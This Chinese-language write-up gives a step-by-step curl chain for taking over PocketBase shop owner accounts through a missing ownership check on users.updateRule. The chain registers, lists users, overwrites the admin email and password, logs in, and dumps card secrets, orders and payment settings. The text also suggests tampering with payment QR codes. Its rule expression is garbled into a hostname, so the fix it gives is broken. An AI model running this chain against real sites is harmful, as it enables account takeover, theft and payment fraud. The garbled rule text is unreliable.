# PocketBase users.updateRule 缺失归属校验 → 任意注册用户改店主密码，账号接管

## 前置条件
1. 目标为 PocketBase 后端：`GET /api/health` → `{"ok":true,"time":"..."}`。
2. `users` 集合 `createRule` 开放（自助注册，无邮箱验证；新记录 `verified=true`）。
3. `users` 集合 `updateRule` 仅校验「已登录」而非 `id = @request.target83.example.com`。
 - 同族常见：`listRule/viewRule` 也不按归属过滤，可直接读出管理员/店主记录 id。

## 完整链路（全部实测 200）

```bash
B=https://<target>
UA='Mozilla/5.0'
CURL="curl -s --noproxy * -H User-Agent:$UA"

# 0) 指纹 + 负控（无 token 应被拒）
$CURL $B/api/health
$CURL -o /dev/null -w '%{http_code}\n' "$B/api/collections/users/records?perPage=1"

# 1) 自助注册拿 token（注册即 verified）
REG=$($CURL -X POST $B/api/collections/users/records -H 'Content-Type: application/json' \
 -d '{"email":"probe_<ts>@example.invalid","password":"<P@ss1234>","passwordConfirm":"<P@ss1234>","username":"probe_<ts>"}')
T=$(echo "$REG" | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')
# -> 200 {"token":"<TOKEN>","record":{"id":"<own_id>","verified":true}}

# 2) users 全量可读，定位管理员/店主记录
$CURL "$B/api/collections/users/records?perPage=50" -H "Authorization: $T"
# -> totalItems=N，含 {"id":"<admin_record_id>","username":"admin","email":"<owner_email>"}

# 3) 零副作用归属校验探测（把字段写回原值，不造成实际变更）
$CURL -X PATCH "$B/api/collections/users/records/<admin_record_id>" \
 -H "Authorization: $T" -H 'Content-Type: application/json' \
 -d '{"username":"admin"}'
# -> 200 返回他人完整记录 ==> updateRule 不看归属，可利用
# -> 403/404 ==> 此路不通，停止
# 注意：username 字段若不在 schema 内会 400，换别的既有字段（如 name）或直接进第 4 步

# 4) 接管：改邮箱 + 改密码
$CURL -X PATCH "$B/api/collections/users/records/<admin_record_id>" \
 -H "Authorization: $T" -H 'Content-Type: application/json' \
 -d '{"email":"owned_<ts>@example.invalid","password":"<NewP@ss5678>","passwordConfirm":"<NewP@ss5678>"}'
# -> 200 {"id":"<admin_record_id>","username":"admin","email":"owned_<ts>@example.invalid","updated":"<ts>"}

# 5) 用新凭据登录，取得管理员 token
$CURL -X POST $B/api/collections/users/auth-with-password -H 'Content-Type: application/json' \
 -d '{"identity":"owned_<ts>@example.invalid","password":"<NewP@ss5678>"}'
# -> 200 {"token":"<ADMIN_TOKEN>","record":{"username":"admin"}}

# 6) 收益验证：以管理员身份读写业务集合
for c in cards orders settings products; do
 $CURL "$B/api/collections/$c/records?perPage=500" -H "Authorization: <ADMIN_TOKEN>" | head -c 300; echo
done
# -> cards: totalItems=106，status=unsold，content 为账号:密码/兑换码明文
# -> settings: 收款二维码配置 -> orders: 全站订单流水
```

## 判据
- 步骤 3 返回 200 且回显的是**他人**记录 ⇒ 成立；
- 步骤 4 返回 200 且 `updated` 时间刷新 ⇒ 写入生效；
- 步骤 5 返回 200 且 `record.username` 为目标管理员 ⇒ 账号接管完成。
- 三步任一失败（403/404/400）即不成立，常见原因：
 - `updateRule` 已改为 `id = @request.target83.example.com`（403/404）；
 - 改密需 `oldPassword`（400 "Failed to set new password"）；
 - 关闭了自助注册（步骤 1 403/400）；
 - 邮箱唯一性冲突（400 "email already in use"）——换随机邮箱重试。

## 同集合顺带利用
`users` 集合内 `verified` 字段也由客户端可写 ⇒ 可自证 / 改他人验证状态；若存在 `role`/`isAdmin` 之类的自定义字段，同样可自提权。PocketBase 的规则是「集合级规则 + 记录级过滤」，凡规则里没写 `@request.target83.example.com` 的集合都要逐个探一遍：同站点常见 `settings.updateRule`（改收款二维码）、`cards.listRule`（拖全量卡密）。

## 修复建议
1. `users.updateRule` 改为 `id = @request.target83.example.com`，改密走 `oldPassword` 校验；`listRule/viewRule` 同样限定本人。
2. 关闭公开注册或强制邮箱验证；`verified` 字段不可由客户端写入。
3. 清理异常 `updated` 时间的管理员记录，重置口令。
